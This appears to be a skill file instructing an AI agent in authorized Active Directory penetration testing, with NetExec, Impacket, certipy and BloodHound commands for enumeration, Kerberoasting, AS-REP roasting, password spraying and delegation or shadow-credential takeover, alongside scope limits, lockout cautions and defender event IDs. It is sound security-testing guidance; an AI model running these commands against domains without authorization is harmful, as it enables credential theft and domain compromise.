---
name: active-directory
description: "Active Directory and Windows domain testing. Use when a scope has a domain controller, LDAP, Kerberos or SMB, or you hold a domain user: BloodHound, roasting, delegation, ACL rights, password spray."
metadata:
  user-invocable: "true"
  credit: "written for osm"
---

# Active Directory

In a domain most ways up are rights somebody gave away. Read first, one account per proof, change nothing without the user's OK.
Put the domain, the DC's full name and its address in the scope. U, P = your account, DC = the domain controller.

1. What is it? nxc smb DC   and   nxc ldap DC (domain, signing). Then an empty login: nxc smb DC -u '' -p '' --shares --users
   A [+] alone is nothing: it counts only if shares or users are listed.
2. Password rules, before any guess: nxc smb DC -u U -p P --pass-pol   and   nxc ldap DC -u U -p P --pso (stricter rules for
   some groups; a normal user often can't see them, so an empty answer is no promise).
3. Read: nxc ldap DC -u U -p P --users   (descriptions often hold passwords), then --admin-count, --find-delegation, --gmsa.
   nxc smb DC -u U -p P -M gpp_password   and   --shares. Map, as a background job:
   bloodhound-ce-python -u U -p P -d DOMAIN -ns DC --dns-tcp -c DCOnly --zip   (asks only the DC).
4. Accounts without pre-authentication: nxc ldap DC -u U -p P --asreproast asrep.txt
5. Service accounts: list, no tickets yet: GetUserSPNs.py DOMAIN/U:P -dc-ip DC   Then ONE with an old password and rights:
   nxc ldap DC -u U -p P --kerberoasting tgs.txt --kerberoast-account NAME   Crack offline: password-cracking.
6. Rights on objects (BloodHound may be out of date, so read them live):
   dacledit.py -action read -principal U -target VICTIM DOMAIN/U:P -dc-ip DC
7. Known bugs, as a check only: nxc smb DC -u U -p P -M nopac ; the same with -M enum_cve (compares build numbers, no proof).
8. Certificate services there (nxc ldap DC -u U -p P -M adcs)? ad-certificates. A login for other hosts? lateral-movement.

Answers
- (Pwn3d!) = admin on that host. STATUS_PASSWORD_MUST_CHANGE or _EXPIRED = the password was right.
- KDC_ERR_PREAUTH_FAILED = wrong password, and it counts. KDC_ERR_ETYPE_NOSUPP = RC4 is off, normal today: use the AES key.
- KRB_AP_ERR_SKEW = your clock differs by more than 5 minutes: the user must set it.

Ask first
- Spray: one password, one round per lockout window, skip users whose BadPW in --users is above 0:
  nxc smb DC -u users.txt -p PASSWORD --continue-on-success
  --no-bruteforce and --jitter do NOT prevent lockouts.
- -M zerologon only tries the login, but up to 2000 times. Any write: group, ACL, SPN (--targeted-kerberoast), new computer.

Never on a live domain
- A Zerologon exploit: it empties the DC's password and breaks the domain. -M resetnightmare: it resets a real password.
- --ntds or a full DCSync, the krbtgt account, golden tickets. After STATUS_ACCOUNT_LOCKED_OUT: stop, tell the user.

Outside osm: poisoning (LLMNR, mitm6), coercion with relay, timeroast. They need broadcast, UDP or a listener the target can reach.
From here show only that relay is possible: nxc smb HOSTS --gen-relay-list out.txt (signing not required).

Proof: one cracked test or service account and one login with it, password masked. For a right: the ACL entry itself. DCSync: the two
replication rights on the domain object, no dump.

Do not report: users readable by a domain user, a service account with an SPN alone, machine account quota 10 alone, delegation on a DC.

Seen by defenders / fix
- Spray 4625, 4771, 4740: banned-password list. AS-REP 4768 with pre-auth type 0: turn pre-auth on. Kerberoast 4769, RC4 (0x17), many
  services: gMSA, AES only. DCSync 4662 from a non-DC, ACL changes 5136: take the right away. Zerologon 5827 to 5831: patch.

## Also: trusts, delegation, LAPS, SCCM, old computer accounts, Server 2025
- Trusts: ldapsearch for (objectClass=trustedDomain), fields trustPartner trustDirection (1 in, 2 out, 3 both) trustAttributes: 0x4 SID filtering
  on, 0x8 forest trust, 0x10 selective authentication, 0x20 inside the forest, 0x40 treated as external. Inside one forest nothing filters SIDs: an
  admin of a child domain owns the forest. That is a finding from reading; never forge a ticket for it.
- Delegation, how to judge --find-delegation: unconstrained on a host that is no DC = whoever owns it gets the tickets of all who log in there.
  Constrained without "protocol transition" gives no usable ticket for others by itself. The service name in a ticket is not protected: a right to
  time/HOST is a right to cifs/HOST (getST.py -altservice). Members of Protected Users and "cannot be delegated" accounts can't be impersonated: try
  another test account before you call it safe.
- Write right on a computer: rbcd.py -delegate-to 'HOST$' -action read DOMAIN/U:P -dc-ip DC shows the present value. Writing it, then
  getST.py -spn cifs/HOST -impersonate TESTUSER, is a change: ask, save the old value, put it back.
- Write right on msDS-KeyCredentialLink (user or computer) = takeover without a new password. certipy shadow auto -account TESTUSER puts the old
  value back. Ask first.
- LAPS: nxc ldap DC -u U -p P -M laps      a password shown to an ordinary user is local admin on that host. One read, masked.
- Old computer accounts ("pre-Windows 2000": userAccountControl 4128, logonCount 0) may have their own name in small letters, without $, as the
  password. Test one, once; STATUS_NOLOGON_WORKSTATION_TRUST_ACCOUNT means it was right. -M pre2k tries them all: ask first.
- SCCM / Configuration Manager: nxc ldap DC -u U -p P -M sccm , or look for (objectClass=mSSMSManagementPoint). Then the playbook sccm.
- Server 2025 as a DC: who may create a dMSA in any OU could take over every account (BadSuccessor, CVE-2025-53779, patched August 2025).
  Read only: nxc ldap DC -u U -p P -M badsuccessor
- Reflected NTLM, CVE-2025-33073, patched June 2025; SMB signing that is required stops it: nxc smb HOST -u U -p P -M ntlm_reflection
- Relay to the DC needs more than SMB signing: LDAP signing and channel binding are in the nxc ldap banner.
- Names without a login: kerbrute userenum -d DOMAIN --dc DC SHORTLIST.txt      it logs each name at the DC. Agreed short lists only.
- DNS: every domain user can usually add names that don't exist yet. An old server name that clients still ask for can be taken. Report the right.
- Bait: an SPN account with an old password that nobody ever used (logonCount 0, no lastLogon) is probably an alarm. Say so before you ask for its ticket.

## Also: FreeIPA
- Linux domain: ldapsearch -x -H ldap://H -b "dc=..,dc=.." without a login often lists people and hosts. With a ticket: ipa hbacrule-find --all, ipa sudorule-find --all: allow_all, or sudo with !authenticate.
